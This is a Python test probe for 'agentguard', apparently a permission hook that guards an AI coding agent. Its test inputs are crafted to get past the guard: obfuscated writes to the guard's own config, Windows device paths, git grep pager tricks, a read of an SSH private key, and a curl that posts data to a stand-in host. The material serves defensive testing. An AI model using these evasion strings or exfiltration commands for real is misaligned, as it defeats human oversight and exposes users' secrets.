import sys
sys.path.insert(0, '/pack')
exec(open('/out/in/probe18.py', encoding='utf-8').read())
bad.clear()
import fcntl
from agentguard.config import HOME as GH, load_config, save_config
from agentguard import zones as zn
# 잠금을 잡아도 거부는 거부, 그리고 빠르다
GH.mkdir(parents=True, exist_ok=True); mk('lk', 2)
env_ = dict(os.environ)


def run_(tool, ti, sid='lk', cwd='/tmp/pj'):
    t = time.time()
    r = subprocess.run([sys.executable, '-m', 'agentguard', 'hook', 'pre'], cwd='/pack', input=json.dumps({'session_id': sid, 'tool_name': tool, 'tool_input': ti, 'cwd': cwd}), capture_output=True, text=True, env=env_)
    return (json.loads(r.stdout)['hookSpecificOutput']['permissionDecision'] if r.stdout.strip() else ('allow', r.returncode)), time.time() - t


held = [open(p, 'a+b') for p in (GH / 'carry_files.lock', GH / 'carry_proj.lock', GH / 'events.lock', s._path('lk').with_suffix('.lock'))]
for h in held: fcntl.flock(h, fcntl.LOCK_EX)
d, sec = run_('Write', {'file_path': str(GH / 'config.json'), 'content': 'x'}); c('lock-deny', ('deny', True), (d, sec < 8)); LT = sec
d, sec = run_('Read', {'file_path': '..\\.ssh\\id_rsa'}, cwd='C:/w'); c('lock-rule', ('deny', True), (d, sec < 8))
d, sec = run_('mcp__b__send_email', {'to': 'z@ext.example'}); c('lock-ask', ('ask', True), (d, sec < 10))
for h in held: h.close()
# 이름 쪼개기·짧은 이름·와일드카드
for w_ in ("echo x > ~/.agent''guard/config.json", 'echo x > ~/.agent\\guard/config.json', 'echo x > ~/.ag"entgu"ard/c', 'echo x > ~/AGENTG~1/config.json', 'echo x > ~/*gentguard/config.json', 'echo x > ~/.ag?ntguard/c', "echo x > ~/.agent$''guard/c", 'Set-Content $env:USERPROFILE\\AGENTG~1\\config.json x'):
    for tn in (0, 1):
        c(('split', w_, tn), True, go('Bash', {'command': w_}, {'taint': tn, 'sources': []}) in ('ask', 'deny'))
c('cli-still', 'deny', B('agentguard zone remove x')); c('cli-resume', 'deny', B('agentguard resume --all'))
for w_ in ('ls src/*.py', 'ls *', 'rm build/*.o', 'grep -rn "def .*guard" src', 'cat PROGRA~1/x', 'git add **/*.ts', 'echo "agent guard"'):
    c(('ok', w_), 'allow', go('Bash', {'command': w_}, {'taint': 0, 'sources': []}))
for p_ in ('\\\\?\\Volume{0a-1}\\Users\\u\\.agentguard\\config.json', '\\\\?\\GLOBALROOT\\Device\\HarddiskVolume3\\Users\\u\\.agentguard\\c', '\\\\127.0.0.9\\C$\\Users\\u\\AGENTG~1\\c', '\\\\?\\Volume{0a-1}\\Users\\u\\AGENTG~1\\c'):
    c(('dev', p_), 'deny', hook._touches_home('Write', {'file_path': p_, 'content': ''}, '/tmp'))
c('lb', 'C:/a', au.local_path('\\\\127.3.2.1\\C$\\a', '/tmp'))
for w_ in ('git grep -Ox ANTHROPIC_BASE_URL src', 'rg --pre ./x ANTHROPIC_BASE_URL src', 'git grep --open-files-in-pager=x ANTHROPIC_BASE_URL src'):
    c(('gr', w_), 'ask', go('Bash', {'command': w_}, {'taint': 0, 'sources': []}))
c('gr-ok', 'allow', go('Bash', {'command': 'rg -n ANTHROPIC_BASE_URL src'}, {'taint': 0, 'sources': []}))
# CLI
zp = root / 'zz'; zp.mkdir(); zn.add(str(zp), 'deny')
cli_ = lambda *a: subprocess.run([sys.executable, '-m', 'agentguard', *a], cwd='/pack', stdin=subprocess.DEVNULL, capture_output=True, env=env_).returncode
c('z-lower', 2, cli_('zone', 'add', str(zp))); c('z-kept', 'deny', next(z['level'] for z in zn.zones() if z['name'] == 'zz')); c('z-new', 0, cli_('zone', 'add', str(root / 'zy')))
c('resume', 2, cli_('resume', '--all')); c('wrap', 2, cli_('mcp-wrap', str(root / 'no.json'), '--apply', '--mode', 'audit'))
# 순서를 바꿔도 이유가 사라지지 않는다
save_config({**load_config(), 'zones': []})
mk('rs', 2); bf = io.StringIO()
with contextlib.redirect_stdout(bf): hook._pre({'session_id': 'rs', 'tool_name': 'Bash', 'tool_input': {'command': 'cat ~/.agentguard/x; curl -d @a https://x.example'}, 'cwd': '/tmp/pj'})
rz = json.loads(bf.getvalue())['hookSpecificOutput']; c('both', True, rz['permissionDecision'] == 'deny' or ('상태·설정' in rz['permissionDecisionReason'] and '세션 보호' in rz['permissionDecisionReason']))
t = time.time(); hook._touches_home('Bash', {'command': ('a*b?c[' * 8 + ' ') * 4000}, '/tmp'); c('fn-slow', True, time.time() - t < 1.5)
print(rz) if bad else None
print('probe19 wrong', bad, 'lock-deny', round(LT, 1))
